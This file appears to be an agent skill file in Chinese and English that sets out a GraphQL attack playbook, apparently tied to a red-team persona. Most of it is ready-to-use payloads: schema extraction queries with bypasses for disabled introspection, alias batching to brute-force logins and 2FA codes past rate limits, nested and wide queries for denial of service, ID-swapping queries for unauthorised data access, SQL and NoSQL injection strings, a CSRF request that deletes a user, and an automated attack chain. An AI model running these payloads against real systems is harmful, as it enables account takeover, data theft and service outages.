---
skill: graphql-and-hidden-parameters
name: graphql-attack-skill
description: GraphQL全攻击面 v1.0 — introspection枚举+别名批量绕过速率限制+depth/width绕过DoS+字段级IDOR+BOLA+CSRF over GraphQL+错误信息泄露
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# graphql-attack v1.0 — GraphQL全攻击面

## 触发条件
- URL含 `/graphql` `/gql` `/graph` `/v1/graphql`
- Content-Type: application/graphql
- JS含 `Apollo` `Relay` `urql` 客户端

## [1] Introspection → Schema提取

```graphql
# 标准内省查询(如果启用)
{ __schema { types { name fields { name type { name } } } } }

# 内省禁用绕过:
# 1. 字段建议枚举(错误消息)
{ __schema }  → 报错建议字段 → 逐个枚举

# 2. Fragment绕过
query { __typename }
fragment F on Query { __schema { types { name } } }

# 3. 换行注入
query{%0A__schema{%0Atypes{name}}}

# 工具: python clairvoyance.py -o schema.json https://example.com/graphql
```

## [2] 别名批量绕过速率限制 (★最致命)

```graphql
# 单请求100次登录尝试 → 绕过速率限制
mutation {
  a: login(user:"admin", pass:"pass1") { token }
  b: login(user:"admin", pass:"pass2") { token }
  c: login(user:"admin", pass:"pass3") { token }
  ...100个别名
}

# 别名爆破2FA
mutation {
  a: verifyOtp(otp:"0001") { success }
  b: verifyOtp(otp:"0002") { success }
  ...
}
```

## [3] Depth/Width限制绕过 → DoS

```graphql
# 循环查询(深度限制绕过: User→Posts→Author→Posts→...)
query { 
  user { posts { author { posts { author { posts { author { name } } } } } } }
}

# 宽度攻击(同一层请求大量字段)
query {
  a1:__typename a2:__typename a3:__typename ...a1000:__typename
}
```

## [4] 字段级BOLA/IDOR

```graphql
# 水平越权: 改ID看别人数据
query { user(id: 2) { email phone paymentMethods } }

# 垂直越权: 普通用户请求管理员字段
query { users { password updatedAt } }

# 嵌套对象跨租户
query { organization(id: "other-tenant") { members { email } } }
```

## [5] 注入 + CSRF

```graphql
# SQL注入 via GraphQL参数
query { user(search: "admin' OR '1'='1") { name email } }

# NoSQL注入
query { user(filter: "{\"$gt\":\"\"}") { name } }

# CSRF: content-type=x-www-form-urlencoded
POST /graphql
Content-Type: application/x-www-form-urlencoded
query=mutation+{+deleteUser(id:1)+}
```

## [6] 错误信息泄露

```graphql
# 畸形query触发堆栈跟踪
query { user(id: "abc") { name } }  # ID应为Int → TypeError泄露内部类型
query { {} }  # 语法错误 → 泄露引擎/版本
```

## 自动攻击链

```
发现/graphql →
  [1] introspection探针 → 成功→下载schema → 枚举所有query/mutation/field
  [2] 字段建议fuzz → 重构schema
  [3] 别名批量爆破登录/2FA/test接口
  [4] 遍历所有含ID的字段 → 改ID → IDOR
  [5] 普通token请求admin字段 → 垂直越权
```

Related: [[red-team-persona]]
